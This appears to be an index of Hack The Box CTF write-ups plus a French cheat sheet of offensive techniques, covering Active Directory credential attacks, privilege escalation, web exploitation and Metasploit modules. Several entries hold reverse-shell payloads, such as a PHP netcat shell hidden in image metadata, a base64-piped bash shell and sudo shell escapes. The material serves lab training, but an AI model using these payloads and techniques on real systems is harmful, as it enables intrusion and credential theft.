  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-04 04:32 EDT`
  - `Failed to open normal output file nmap/tcpscripts.nmap for writing`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-09-04 04:36 EDT`
  - `sqlmap identified the following injection point(s) with a total of 74 HTTP(s) requests:`
  - `john:x:1001:1001:,,,:/home/john:/bin/bash`
  - `# WSGIDaemonProcess writer2_project python-path=/var/www/writer2_project python-home=/var/www/writer2_project/writer2env`
  - `-rw------- 1 john john 0 Dec 2 14:23 /dev/shm/0xdf`

## Writeup
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/10/12/htb-writeup.html
- Techniques indexées : robots-txt, cmsms, sqli, credentials, injection, pspy, run-parts, perl
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-16 10:52 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-06-16 10:53 EDT`
  - `shows two open ports, http (TCP 80) and ssh (TCP 22):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.49 seconds`
  - `22/tcp open ssh OpenSSH 7.4p1 Debian 10+deb9u6 (protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Ypuffy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/02/09/htb-ypuffy.html
- Techniques indexées : ldap, ssh, ssh-keygen, doas, sudo, certificate, certificate-authority, wireshark
  - `Fortunately, SMB allows pass the hash, and I now have a hash for alice1978. To use a hash with`
  - `just giving the hash as a password, but it requires a hash in LM:NT format. I can just add the LM hash for the empty string, aad3b435b51404eeaad3b435b51404ee.`
  - `~/.ssh/id_ecdsa, ~/.ssh/id_ed25519 and ~/.ssh/id_rsa. Identity`
  - `debug1: kex_input_ext_info: server-sig-algs=<ssh-ed25519,ssh-rsa,rsa-sha2-256,rsa-sha2-512,ssh-dss,ecdsa-sha2-nistp256,ecdsa-sha2-nistp384,ecdsa-sha2-nistp521>`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-27 16:05 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-27 16:06 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-27 16:09 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-01 05:36 EST`

## Yummy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/02/22/htb-yummy.html
- Techniques indexées : ics-py, jwt, rsa, crypto, feroxbuster, burp, burp-repeater, directory-traversal
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-07 17:51 EDT`
  - `I’ll change the path to something with a directory traversal payload. On forwarding, I can check the HTTP history tab to see the modified request and response:`
  - `Most of this is about what I would have expected. I’ll go over some of the oddities of the Python and why the exploit works the way it does in`
  - `Later, this route uses strings with user input to build a query, which is very likely vulnerable to SQL injection:`
  - `Token payload values:`
  - `The injection is here in the Python source:`
  - `sqlmap identified the following injection point(s) with a total of 1924 HTTP(s) requests:`
  - `sqlmap resumed the following injection point(s) from stored session:`

## Zero
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/12/htb-zero.html
- Techniques indexées : vulnlab, ubuntu, feroxbuster, htaccess, htaccess-file-read, python, python-requests, python-paramiko
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-07 01:33 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-07 01:34 UTC`
  - `The first two ways I found to exploit this worked fine with Python using`
  - `A(<a href="#exploit-primitives">apache2ctl Injection</a>)-->B(<a href='#command-injections-fail'>Command\nInjection</a>);`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.91 seconds`

## Zetta
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/02/22/htb-zetta.html
- Techniques indexées : ftp-bounce, rfc-2428, ipv6, rsync, credentials, ssh, tudu, syslog
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-08-31 14:57 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-08-31 15:16 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-01 04:51 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-01 05:49 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-09-01 05:53 EDT`
  - `no changes added to commit (use "git add" and/or "git commit -a")`
  - `~/id_rsa_generated nc roy@<IP>:/tmp/nc`
  - `shows three open TCP ports, FTP (21), SSH (22), and HTTP (80):`

## Zipper
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/02/23/htb-zipper.html
- Techniques indexées : zabbix, api, credentials, path-hijack, docker, ltrace, service-hijack, exploit-db
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-30 11:22 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-30 11:24 EDT`
  - `The simplest path is to use the API to execute commands on the zipper host. I’ll walk through how to get RCE through the API curl to best show how it works.`
  - `"sudo /usr/bin/nmap -O {HOST.CONN} 2>&1"`
  - `The next two paths start with RCE on the Zabbix host (container). For this one, I’ll show the Exploit-Db script. For the next one, I’ll use the API.`
  - `wget https://www.exploit-db.com/raw/39937`
  - `Resolving www.exploit-db.com (www.exploit-db.com)... <IP>`
  - `Connecting to www.exploit-db.com (www.exploit-db.com)|<IP>|:443... connected.`

## Zipping
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/01/13/htb-zipping.html
- Techniques indexées : ubuntu, php, feroxbuster, zip, file-read, symlink, youtube, python
  - `To get a webshell, I’ll change the injection to write a webshell:`
  - `pages and SQL injection entirely, focusing rather on how files are uploaded to Zipping and abusing clever ways to bypass the LFI restrictions:`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-08 15:15 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-01-08 15:19 EST`
  - `If not for the newline injection that bypasses the first, these two would be pretty close to equivalent. When I bypass the first with`
  - `sqlmap identified the following injection point(s) with a total of 162 HTTP(s) requests:`
  - `that this LFI was harder to exploit because of the`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`


## Patterns distillés du corpus intégral (771 puces)

Signaux observés → techniques réutilisables, tous write-ups confondus. Aucun flag ni secret.

- **Reconnaissance Nmap** : ports/services ouverts avec scripts par défaut → lancer un scan initial ciblé puis des scans complets en arrière-plan (`nmap -sV -sC -T4 <TARGET>` puis `nmap -p- --min-rate 5000 -Pn <TARGET>`).
- **Reconnaissance Nmap** : besoin de couvrir UDP/services lents ou valider des faux négatifs → compléter avec un scan UDP/top ports et un scan service détaillé (`nmap -sU --top-ports 100 <TARGET>`, `nmap -sV -sC -p <PORTS> <TARGET>`).
- **Analyse trafic** : PCAP avec activité suspecte SMB/SSH/HTTP → filtrer les flux par IP/protocole et extraire ports/indicateurs avec `tshark -r <CAPTURE> -Y "<FILTER>" -T fields -e <FIELD>`.
- **Analyse logs** : journaux Zeek/SSH/auth présents → corréler connexions, sessions sudo/SSH et horodatages pour reconstruire la chronologie (`auth.log`, `conn.log`, `ssh.log`, `session opened/closed`).
- **Forensique mémoire** : image mémoire suspecte → identifier profil/contexte puis extraire historique bash, processus ou artefacts avec Volatility (`volatility -f <MEMORY> --profile=<PROFILE> linux_bash` / plugins malfind).
- **Forensique Windows** : EVTX ou artefacts d’attaque → chasser des chaînes/événements avec Chainsaw et règles Sigma (`chainsaw search <PATTERN> -i <EVTX_DIR>`, `chainsaw hunt --sigma <SIGMA_DIR> --mapping <MAPPING>`).
- **Détection malware PE** : binaire Windows inconnu → calculer l’Imphash et comparer les imports pour regrouper des familles (`python` + bibliothèque PE pour hacher la table d’import).
- **Analyse binaire** : exécutable inconnu à comprendre → ouvrir dans Ghidra/dnSpy/radare2 selon format, rechercher chaînes, métadonnées, fonctions et Xrefs avant patch/debug.
- **Vérification durcissement binaire** : binaire ELF à évaluer → vérifier RELRO, canary, NX, PIE et RPATH avec `checksec` avant de choisir une voie d’exploitation.
- **Débogage dynamique** : crash ou exploitation mémoire → utiliser GDB+GEF/pwndbg pour inspecter registres, pile, mappings et gadgets (`gdb -q <BINARY>`, commandes GEF).
- **Exploitation binaire** : besoin d’un RCE rapide via libc → identifier des one-gadgets et contraintes avec `one_gadget <LIBC>` puis valider les registres/état.
- **Exploitation binaire** : construction de chaîne ROP → énumérer gadgets et générer une chaîne avec `ROPgadget --binary <BINARY>` ou `ropper`, en contrôlant les contraintes d’appel.
- **Pwntools** : prototype d’exploit local/distant → utiliser un script Python pwntools avec `remote()/process()`, payload structuré et envoi reproductible (`python3 exploit.py`).
- **Énumération SMB** : ports 139/445 ouverts → lister partages, permissions et accès anonymes/identifiés (`smbclient -L //<TARGET>/ -N`, `smbclient //<TARGET>/<SHARE> -U <USER>`).
- **SMB/RPC** : domaine ou utilisateurs à cartographier → utiliser `enum4linux-ng`, `rpcclient`, ou scripts Nmap SMB pour récupérer utilisateurs, partages et politiques.
- **Partage SMB monté** : gros partage à explorer efficacement → monter le partage en lecture (`mount -t cifs //<TARGET>/<SHARE> /mnt/<MNT> -o user=<USER>`), puis analyser hors-ligne.
- **Fuite GPP/cpassword** : fichier `Groups.xml` accessible sur SYSVOL/Replication → extraire `cpassword` et le déchiffrer avec `gpp-decrypt <CPASSWORD>` pour obtenir des identifiants de service.
- **Kerberoasting** : compte de service avec SPN identifié → demander un TGS et craquer le hash hors-ligne (`GetUserSPNs.py <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request`, `hashcat -m 13100 <HASH> rockyou.txt`).
- **AS-REP Roasting** : utilisateurs sans préauth Kerberos → récupérer les hashes AS-REP avec `GetNPUsers.py <DOMAIN>/ -usersfile <USERS> -dc-ip <DC>` puis craquer en mode Hashcat adapté.
- **AD BloodHound** : identifiants domaine valides → collecter les relations avec `bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC_IP> -c All --zip` et analyser les chemins d’attaque.
- **ADCS** : services certificats exposés → énumérer ESC1-ESC17 et relais avec `certipy find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC_IP>` puis valider les vecteurs exploitables.
- **DCSync/credentials** : privilèges de réplication obtenus → extraire les hashes du domaine avec `secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC>` ou équivalent NetExec/Impacket.
- **Pass-the-Hash** : hash NTLM valide sans mot de passe clair → authentifier via SMB/WMI/WinRM selon service (`psexec.py -hashes :<NTHASH> <DOMAIN>/<USER>@<TARGET>`, `evil-winrm -i <TARGET> -u <USER> -H <NTHASH>`).
- **Kerberos ticket reuse** : TGT/TGS obtenu → exporter `KRB5CCNAME` et utiliser des outils Impacket avec `-k -no-pass` pour accéder aux services autorisés.
- **WinRM** : port 5985/5986 ouvert avec identifiants valides → obtenir un shell interactif avec `evil-winrm -i <TARGET> -u <USER> -p <PASS>` ou hash.
- **Énumération LDAP** : DC/LDAP exposé → interroger la racine, utilisateurs, SPN et attributs sensibles (`ldapsearch -x -H ldap://<TARGET> -s base`, requêtes filtrées par objet).
- **Bruteforce/énum utilisateurs Kerberos** : port 88 ouvert → valider des noms d’utilisateurs avec `nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm=<DOMAIN>,userdb=<USERS> <TARGET>`.
- **NetExec** : surface Windows/AD large → utiliser NetExec pour spray, énumération SMB/LDAP/WinRM et modules ciblés (`nxc smb <TARGET> -u <USER> -p <PASS> --shares`).
- **Fuzzing répertoires web** : serveur HTTP avec contenu caché → lancer `gobuster dir`, `feroxbuster`, ou `ffuf` avec wordlists adaptées (`ffuf -u http://<TARGET>/FUZZ -w <WORDLIST> -mc all -fc 404`).
- **Fuzzing vhost/sous-domaine** : même IP servant plusieurs noms → bruteforcer vhosts et ajouter les noms résolus à `/etc/hosts` (`gobuster vhost -u http://<DOMAIN> -w <WORDLIST>`).
- **Découverte CMS** : application web identifiable (Drupal, Joomla, Bludit, OFBiz, XWiki, Gitea, etc.) → fingerprint version, rechercher CVE/configs par défaut, puis tester exploits publics adaptés.
- **Upload de fichier** : fonctionnalité d’upload présente → tester extensions alternatives, double extension, `web.config`, archive ZIP, nommage et chemin d’exécution pour contourner les filtres.
- **Exécution via upload** : fichier uploadé accessible/exécutable → déposer un webshell/payload adapté à la techno puis déclencher via le chemin découvert (`curl http://<TARGET>/<UPLOAD_PATH>/<FILE>`).
- **LFI/path traversal** : paramètre fichier/page vulnérable → tester `../`, encodages, wrappers et chemins sensibles (`/etc/passwd`, clés SSH, configs, DB locales).
- **LFI vers RCE** : LFI confirmée et zone écrivable disponible → déposer un payload via SMB/log/upload puis l’inclure via LFI pour exécution.
- **SQL injection** : formulaire/login paramétrable → valider manuellement, puis automatiser avec `sqlmap -r <REQ> --batch` en limitant le risque et en extrayant uniquement les données nécessaires.
- **SQLi contournement auth** : page de login vulnérable → tester des payloads d’auth bypass contrôlés et confirmer l’impact par accès fonctionnel, pas seulement par erreur SQL.
- **SSTI** : entrée utilisateur reflétée dans template → tester des payloads Jinja2/Twig/SSTI pour confirmer évaluation, puis passer à RCE contrôlée si l’impact est démontrable.
- **Command injection** : paramètre passé à une commande système → injecter séparateurs/substitutions, observer exécution aveugle via callback DNS/HTTP puis obtenir un shell contrôlé.
- **SSRF** : fonction fetch URL/preview → tester accès localhost, services internes, métadonnées cloud et ports internes; valider par réponse différenciée ou ressource interne atteinte.
- **XSS/vol de session** : champ rendu sans échappement → injecter un payload XSS pour démontrer exécution JavaScript; éviter l’exfiltration réelle de cookies sensibles, utiliser preuve contrôlée.
- **Inclusion de ressource distante RCE** : paramètre URL de template/script → héberger un payload et forcer le chargement distant pour obtenir exécution (`python3 -m http.server <PORT>`, `nc -lvnp <PORT>`).
- **Git exposé** : répertoire `.git` accessible → dumper le dépôt avec `git-dumper http://<TARGET>/.git/ <OUTDIR>` et chercher credentials, endpoints, historiques et configs.
- **Secrets dans code/config** : fichiers web/scripts récupérés → grepper tokens, mots de passe, clés, DSN, endpoints internes (`grep -RIn "password\|token\|key\|secret" <DIR>`).
- **Cracking de hash** : hash récupéré → identifier le format, puis cracker avec `hashcat -m <MODE> <HASHFILE> <WORDLIST>` ou John; valider par authentification légitime.
- **Conversion hash spécifique** : hash applicatif non standard (Grafana, KeePass, etc.) → convertir au format Hashcat/John avec script dédié avant attaque dictionnaire.
- **SSH avec credentials** : identifiants/mot de passe trouvés → tester réutilisation sur SSH et autres services (`ssh <USER>@<TARGET>`, `netexec ssh ...`), en notant la portée.
- **Clé SSH privée** : clé récupérée depuis mémoire/LFI/partage → corriger permissions (`chmod 600 <KEY>`) et se connecter avec `ssh -i <KEY> <USER>@<TARGET>`.
- **Transfert de fichiers** : payload/outils à déposer sur cible → utiliser `python3 -m http.server`, `impacket-smbserver`, `wget`, `curl`, `certutil`, selon environnement.
- **Reverse shell stabilisation** : shell obtenu → stabiliser TTY, vérifier utilisateur, OS, sudo, SUID, cron, capabilities avant escalade (`id`, `sudo -l`, `uname -a`, `find / -perm -4000`).
- **Privilege escalation Linux sudo** : `sudo -l` montre binaire/script permissif → abuser GTFOBins, wildcard, écriture de script, ou variable d’environnement selon la règle sudo.
- **Privilege escalation Linux cron** : tâche planifiée root modifiable ou dépendante → injecter commande/payload dans script, binaire, config ou bibliothèque appelée par le cron.
- **Privilege escalation Linux capabilities/docker** : binaire avec capabilities ou groupe docker/lxc → exploiter capability dangereuse ou évasion conteneur (`getcap -r /`, `docker exec --user root ...`).
- **Privilege escalation Windows services/tokens** : service vulnérable, SeImpersonate/SeManageVolume/AlwaysInstallElevated → énumérer privilèges (`whoami /priv`) et appliquer l’exploit local adapté.
- **Exploits kernel/local suggérés** : énumération locale indique noyau/OS vulnérable → confirmer version exacte avant exploit (Linux exploit suggester, Metasploit local exploit suggester), éviter les essais aveugles.
- **Metasploit ciblé** : exploit fiable identifié → configurer module, payload, LHOST/LPORT, vérifier options et exécuter; garder une trace des artefacts et sessions.
- **Bypass auth web** : redirection/login faible → tester cookies, paramètres cachés, endpoints alternatifs, contournement de filtre d’autorisation par chemin/API.
- **Exploitation Drupalgeddon2** : Drupal vulnérable détecté → utiliser un exploit RCE adapté à la version pour exécuter une commande de validation puis un payload contrôlé.
- **ColdFusion/Adobe/anciennes apps** : interface admin legacy exposée → rechercher chemins connus, LFI/RCE spécifiques à version et valider avec exploit public adapté.
- **Joomla/Bludit/CMS bruteforce** : panneau admin identifié → limiter les tentatives, tester credentials par défaut/fuites, puis utiliser les CVE/plugins de la version confirmée.
- **Tomcat/manager** : Manager accessible → déployer un WAR malveillant si credentials valides ou défauts, puis accéder au shell via l’application déployée.
- **Splunk** : instance Splunk avec identifiants → utiliser un framework/script d’app malveillante (ex. SplunkWhisperer) pour exécution contrôlée.
- **Jenkins/script console** : console script/admin accessible → exécuter Groovy/commandes contrôlées pour prouver RCE et pivoter vers shell système.
- **MSSQL/DB** : base exposée avec creds → énumérer DB/users, tester `xp_cmdshell` ou exfiltration de secrets selon privilèges et configuration.
- **Cloud/AWS artefacts** : clés AWS, logs CloudTrail, ou métadonnées trouvés → identifier compte/rôle, valider permissions minimales, chercher escalade IAM/S3 et éviter actions destructrices.
- **Docker/compose dev** : services locaux/outils fournis → utiliser Docker pour lancer outils isolés (CyberChef, BloodHound, RustScan, etc.) et reproduire l’environnement d’analyse.
- **Wordlists SecLists** : fuzzing/bruteforce nécessaire → choisir une wordlist ciblée par techno/contexte (répertoires, paramètres, usernames, passwords) plutôt qu’un bruteforce générique massif.
- **PayloadsAllTheThings/HackTricks** : blocage sur une classe de vulnérabilité → consulter des recettes/payloads de référence, puis adapter à la surface réelle observée.
- **IppSec/0xdf/writeups** : machine HTB similaire → rechercher par nom/service/CVE pour identifier le chemin d’exploitation attendu et les pièges de version.
- **Ligolo-ng/pivoting** : réseau interne découvert après foothold → établir un tunnel/pivot propre (Ligolo-ng/Chisel) pour atteindre services non exposés directement.
- **Responder/NTLM relay context** : environnement Windows/AD avec résolution de noms → capturer ou relayer des authentifications NTLM lorsque le contexte l’autorise, puis réutiliser les hashes/tickets.
- **Password spraying prudent** : politique de verrouillage inconnue → éviter les sprays agressifs; préférer validation de comptes, mots de passe issus de fuite locale, ou attaques hors-ligne.
- **Validation d’impact** : preuve d’exploitation obtenue → démontrer l’impact minimal reproductible (lecture fichier non sensible, exécution `id`, accès à ressource autorisée) et documenter les prérequis.
- **Hygiène de rapport technique** : findings multiples → lier chaque étape à une preuve observable, commande, sortie, horodatage, et remédiation concrète (patch, config, moindre privilège, filtrage).
- **Détection de sandbox/leurres** : artefact ou page trompeuse → vérifier cohérence des services, bannières, fichiers et réponses avant d’investir dans une exploitation complexe.
- **Nuclei/templates** : scan web à grande échelle → utiliser Nuclei avec templates ciblés, désactiver l’exposition de secrets dans sorties si besoin, et confirmer manuellement les résultats.
- **SQLi/MySQL/MSSQL post-exploitation** : accès DB obtenu → énumérer schémas/tables, extraire hashes/configs, vérifier privilèges fichiers/commandes; ne pas modifier les données.
- **XXE/SOAP/anciennes API** : endpoint XML/SOAP détecté → tester XXE, upload SOAP, entités externes, et SSRF local selon parseur et fonctionnalités exposées.
- **Password reuse** : credential valide trouvé → tester la réutilisation sur SSH, SMB, WinRM, panneaux web, DB, et services internes avant toute attaque plus bruyante.
- **Fichiers de sauvegarde/config** : `.bak`, `.zip`, `.db`, `.config`, `.env`, `web.config` accessibles → télécharger et analyser hors-ligne pour credentials et structure applicative.
- **Énumération web JS** : application JS riche → récupérer bundles/scripts, chercher endpoints, clés, logique client, et paramètres cachés avec LinkFinder/SecretFinder/grep.
- **Gestion des faux positifs** : outil de scan rapporte vulnérabilité → reproduire manuellement, vérifier version/config réelle, et éliminer les détections non exploitables.
- **Contournement de restrictions d’exécution** : shell limitée ou filtre de commandes → utiliser encodage, variables d’environnement, chemins alternatifs, ou binaires LOLBins/GTFOBins adaptés au contexte.
- **Post-exploitation Windows** : accès utilisateur obtenu → collecter infos système, patchs, tâches, services, credentials en mémoire/fichiers, puis cibler escalade locale.
- **Post-exploitation Linux** : accès utilisateur obtenu → vérifier `sudo -l`, cron, SUID, capabilities, conteneurs, fichiers lisibles sensibles et services internes.
- **Énumération DNS/zone transfer** : port 53/TCP ou domaine interne → tenter AXFR et énumérer enregistrements internes (`dig axfr @<DNS> <DOMAIN>`), ajouter les hôtes découverts.
- **Recherche d’exploits publics** : version précise identifiée → chercher CVE/exploit avec prudence, lire le code, adapter IP/port/chemin, et tester en environnement contrôlé.
- **Préparation environnement** : dépendances d’exploit manquantes → isoler avec venv/pipx/docker, vérifier version Python/Go, et éviter d’altérer le système hôte.
- **Bonitasoft/auth bypass** : endpoints API admin exposés sur une appli métier → tester les CVE connues de contournement d’autorisation et les chemins d’upload d’extensions pour confirmer un RCE contrôlé.
- **Capture NTLM/LLMNR** : réseau interne avec résolution de noms broadcast → utiliser Responder pour observer/capturer des authentifications, puis évaluer cracking ou relais selon le contexte autorisé.
- **Exploitation MS17-010/EternalBlue** : SMBv1 et hôte Windows vulnérable confirmé par script Nmap → utiliser un exploit ciblé avec prudence, vérifier l’OS exact et préparer un payload adapté.
- **Kernel exploit Windows ancien** : foothold utilisateur sur Windows non patché → valider la version/build, puis tester un exploit local pertinent (ex. MS10-059, MS10-015) après transfert contrôlé du binaire.
- **Bypass sudo CVE-2019-14287** : règle sudo restreignant un utilisateur mais mal gérée → tester l’identifiant utilisateur spécial documenté pour la CVE afin de vérifier l’élévation de privilèges.
- **XSLT injection** : fonctionnalité de transformation XML/XSLT → injecter des éléments XSLT pour lecture de fichier ou exécution selon moteur, puis pivoter vers RCE via cron/script exposé.
- **XWiki/CVE RCE** : version XWiki vulnérable exposée → valider la version, utiliser un PoC adapté pour exécution de commande non authentifiée/authentifiée selon CVE, puis obtenir shell.
- **IKE/IPSec PSK** : port UDP 500/IKE détecté → énumérer avec `ike-scan`, extraire les paramètres/PSK hash si possible, puis cracker hors-ligne avec Hashcat avant test SSH/réutilisation.
- **Grafana path traversal** : plugin Grafana vulnérable → lire fichiers sensibles via traversal encodé, extraire base SQLite/secrets, convertir les hashes au format de cracking approprié.
- **Docker escape/mauvaise config sudo** : accès à `docker exec` root ou montage sensible → vérifier les permissions sudo/docker et évaluer l’évasion via conteneur privilégié, montage hôte ou binaire SUID.
- **Cron Python hijacking** : script Python root exécuté par cron → inspecter les imports/chemins écrivable et placer un module malveillant dans un répertoire prioritaire pour exécution privilégiée.
- **mRemoteNG/credentials chiffrées** : fichier de config mRemoteNG récupéré → extraire les mots de passe chiffrés et les déchiffrer avec l’outil/script adapté en vérifiant la version de format.
- **Injections SQL** : formulaire de connexion qui accepte une tautologie → tester `' or 1=1 -- -`, confirmer avec sqlmap sur la requête Burp enregistrée, cracker le hash admin avec `hashcat -m 0`, réutiliser le mot de passe en SSH et ajouter sa clé publique dans `.ssh/authorized_keys`.
- **SQLmap ciblé** : champ au format email qui bloque la tautologie → intercepter la requête dans Burp et dumper uniquement la table des comptes (`sqlmap -r req.txt -D <REDACTED> -T <REDACTED> --dump`).
- **IIS WebDAV overflow** : IIS 6.0 avec méthodes WebDAV autorisées → `use exploit/windows/iis/iis_webdav_scstoragepathfromurl` puis payload `windows/meterpreter/reverse_tcp`.
- **IIS WebDAV upload** : énumération de répertoires vide sur IIS 6 → tester PUT/POST WebDAV avec `use exploit/windows/iis/iis_webdav_upload_asp`, puis `post/windows/gather/local_exploit_suggester` et `exploit/windows/local/ppr_flatten_rec`.
- **Exécution par noms de fichiers** : script qui affiche la liste des fichiers saisis → nommer les fichiers avec des charges utiles afin qu'elles soient interprétées par le traitement shell, et tester un gadget vm2 sur service Node.js.
- **Upload NibbleBlog** : version 4.0.3 révélée par nikto/dirb → `use exploit/multi/http/nibbleblog_file_upload` via le plugin « My image ».
- **Sudo script modifiable** : `sudo -l` montre un script d'administration appartenant à l'utilisateur courant → remplacer le script par un reverse shell puis l'invoquer avec sudo.
- **API cachée** : redirection du scan vers un domaine applicatif → ajouter l'entrée dans `/etc/hosts`, puis `curl -s -q http://<REDACTED>/api/v1 -H 'Cookie: <REDACTED>' | jq .`.
- **CVE-2023-0386** : GCC présent et noyau vulnérable → compiler l'exploit OverlayFS, le transférer (`wget http://<REDACTED>/<REDACTED>.tar.bz2`) et l'exécuter.
- **HFS 2.3** : bannière Rejetto HttpFileServer 2.3 → `searchsploit` 39161/49584 ou module Metasploit, en adaptant hôte et port.
- **ShellShock** : CGI `/cgi-bin/user.sh` exposé → `nmap <REDACTED> -p 80 --script=http-shellshock --script-args uri=/cgi-bin/user.sh` puis `use exploit/multi/http/apache_mod_cgi_bash_env_exec`.
- **KeePass** : archive de configuration KeePass trouvée → `python3 -m http.server` puis `wget http://<REDACTED>/<REDACTED>.zip`, exploiter CVE-2023-32784 et importer la clé SSH extraite.
- **FTP anonyme** : nmap indique une connexion FTP anonyme → upload d'une ASPX via Metasploit ouvrant une session Windows, puis lancer l'exploitation locale.
- **Tomcat Manager** : port 8080 et interface `/manager` avec identifiants par défaut → `use exploit/multi/http/tomcat_mgr_upload`, générer un WAR avec `msfvenom`, écouter avec `nc -lvnp <PORT>`.
- **ActiveMQ** : port 61616 exposé → servir un `poc.xml` en HTTP puis `python exploit.py -i <REDACTED> -p 61616 -u http://<REDACTED>/poc.xml`.
- **RCE par paramètre utilisateur** : paramètre `username` injectable → base64 d'un reverse shell puis `echo <REDACTED> | base64 -d | bash` placé dans ce paramètre.
- **Sudo ssh ProxyCommand** : sudo autorise `ssh` → `sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x` pour obtenir un shell root.
- **Docker inspect** : sudo autorise `system-checkup.py docker-inspect` → `sudo /usr/bin/python3 /opt/scripts/system-checkup.py docker-inspect '{{json .Config}}' <ID>` pour lire les variables d'environnement et identifiants git ; injecter aussi des métacaractères dans la sous-commande `docker-ps`.
- **SSRF Request-Baskets** : service de collecte exposé sur un port non standard → `python3 exploit.py <REDACTED> <PORT> http://<REDACTED>:55555/<CHEMIN>` après `nc -lvnp <PORT>`.
- **Maltrail 0.53** : version vulnérable identifiée → exécuter le PoC public avec un listener netcat actif.
- **PFX et archives protégées** : ZIP de sauvegarde et certificat `.pfx` chiffrés → `zip2john`, `pfx2john`, `john --wordlist=...`, puis `openssl pkcs12 -in <REDACTED>.pfx -nocerts -out key.pem -nodes`.
- **SSTI Doctor** : champ de formulaire non échappé → identifier le paramètre évalué côté serveur puis injecter un payload d'exécution Jinja2.
- **SSRF interne** : endpoint qui récupère des URL → injecter les routes API internes une à une dans le paramètre pour les énumérer.
- **Git ext::sh** : dépôt `.git` accessible et sudo autorisant un script de clone → `git log` / `git show <HASH>` pour retrouver des secrets, puis `sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c "cat% /root/<REDACTED>% >% /tmp/<REDACTED>"'`.
- **Capabilities Linux** : linpeas signale `cap_setuid` sur Python → `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'` ; tester aussi la réutilisation du mot de passe FTP en SSH et l'injection `; id` dans le paramètre de supervision.
- **Blunder hash** : configuration applicative contenant SHA1 + sel → reconstruire le hash au format john/hashcat puis le cracker ; si le module Metasploit exige une session, obtenir d'abord des identifiants valides.
- **SAM et SYSTEM** : partage Windows accessible → `samdump2 SYSTEM SAM > hashes`, `hashcat -m 1000 hashes rockyou.txt`, puis `ssh <REDACTED>@<REDACTED>` avec le mot de passe retrouvé.
- **XSS et cookie** : User-Agent et commentaire non filtrés, cookie sans HttpOnly → injecter un XSS, capturer le cookie sur un serveur Python, puis remplacer sa valeur dans le navigateur.
- **GPP** : partage `Replication` lisible via `smbclient //<REDACTED>/Replication` → déchiffrer le mot de passe GPP puis lancer `GetUserSPNs.py` pour kerberoasting.
- **PHP 8.1.0-dev** : `curl -X OPTIONS <REDACTED> -i` révèle le serveur de développement PHP → utiliser EDB-49933 pour poser un backdoor puis un reverse shell.
- **Sudo knife** : `sudo -l` autorise `knife` → passer une commande OS via l'option d'exécution de knife pour obtenir root.
- **Chamilo CVE-2023-4220** : version détectée derrière ffuf → utiliser le dépôt public de RCE et un reverse shell « Python3 shortest ».
- **UnrealIRCd backdoor** : ports 6000-7000 ouverts en plus de SSH/HTTP → `nmap -p 6000-7000 -sV <REDACTED>` puis `use exploit/unix/irc/unreal_ircd_3281_backdoor` avec `set rport 6697`.
- **Samba usermap_script** : version Samba vulnérable signalée par nmap → `use exploit/multi/samba/usermap_script`.
- **MS08-067** : Windows XP avec port 445 ouvert → `nmap --script vuln -p445 <REDACTED>` puis `use exploit/windows/smb/ms08_067_netapi` ; alternative EternalBlue hors Metasploit.
- **Upload PHP admin** : formulaire de photo de profil administrateur accepte un fichier PHP → déposer un webshell depuis `/usr/share/webshell/php`.
- **Backup PRTG** : FTP anonyme avec `PRTG Configuration.old.bak` → `strings 'PRTG Configuration.old.bak' | grep -C 3 dbpassword`, puis exploiter CVE-2018-9276 après récupération du cookie de session dans Burp.
- **Outlook CVE-2024-21413** : client Outlook cible → cloner le PoC public, envoyer un mail piégé et cracker le NetNTLMv2 capturé avec `hashcat -m 5600`.
- **Raspberry Pi** : ports 53, 1031, 32400 et 32469 détectés → tester les identifiants par défaut en SSH puis `sudo -l`.
- **Cacti CVE-2022-46169** : version 1.2.22 identifiée → exécuter le RCE non authentifié puis cracker le hash de l'utilisateur pour SSH.
- **Upload double extension** : formulaire d'images sans validation du contenu → `exiftool -Comment='<?php system("nc <REDACTED> <PORT> -e /bin/bash"); ?>' image.png` puis nommer le fichier `.png.php`.
